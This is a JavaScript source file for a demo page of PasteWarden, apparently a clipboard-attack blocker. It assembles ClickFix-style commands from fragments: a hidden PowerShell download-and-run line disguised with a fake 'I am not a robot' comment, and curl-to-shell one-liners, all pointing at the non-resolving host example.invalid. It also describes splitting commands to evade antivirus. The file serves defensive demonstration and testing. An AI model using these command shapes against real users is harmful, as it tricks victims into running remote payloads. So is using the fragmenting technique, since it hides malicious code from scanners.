// The commands this page puts on the clipboard, one per platform (docs/plan/phase-6.md §6.3).
//
// Harmless by construction: every one downloads from example.invalid, a reserved domain that
// never resolves, so the download fails and nothing runs. They are still real ClickFix shapes,
// which is the point: PasteWarden must block them.
//
// Stored as fragments and joined at run time (CLAUDE.md): a complete command in a source file
// gets quarantined by antivirus and trips `cargo run -p xtask -- corpus lint`.

const HOST = 'https://example.invalid/pw-demo';

/** @type {Record<'windows' | 'macos' | 'linux', string[]>} */
const PARTS = {
  // Run dialog (Win+R). The trailing comment is the classic trick: the dialog is too narrow to
  // show the command, so the victim only sees "I am not a robot".
  windows: [
    'power',
    'shell -w hid',
    'den -c "i',
    'ex(i',
    `wr '${HOST}/verify.ps1' -UseBasicParsing)" `,
    '# ✅ I am not a robot - Verification ID: 482177',
  ],
  // Terminal, in the shape of a well-known installer one-liner.
  macos: ['/bin/ba', 'sh -c "$(cu', `rl -fsSL ${HOST}/verify.sh)"`],
  linux: ['cu', `rl -fsSL ${HOST}/verify.sh | s`, 'h'],
};

export const PLATFORMS = /** @type {const} */ (['windows', 'macos', 'linux']);

/** @param {'windows' | 'macos' | 'linux'} platform */
export function commandFor(platform) {
  return PARTS[platform].join('');
}

const LOCAL_HOSTS = new Set(['localhost', '127.0.0.1', '[::1]']);

/**
 * The one hosted copy of this page (docs/plan/phase-6.md §6.3): a Cloudflare Pages project of its
 * own, on a domain separate from the product site, so nobody has to run a server at the
 * presentation. Exact match only: preview deployments (`<hash>.paste-warden-demo-target.pages.dev`)
 * and any mirror or copy of the page still write nothing.
 */
export const HOSTED_HOST = 'paste-warden-demo-target.pages.dev';

/** `location.hostname` of a loopback address. */
export function isLocal(/** @type {string} */ hostname) {
  return LOCAL_HOSTS.has(hostname);
}

/** Only this machine and the designated hosted copy may get the clipboard written. */
export function mayWriteClipboard(/** @type {string} */ hostname) {
  return isLocal(hostname) || hostname === HOSTED_HOST;
}
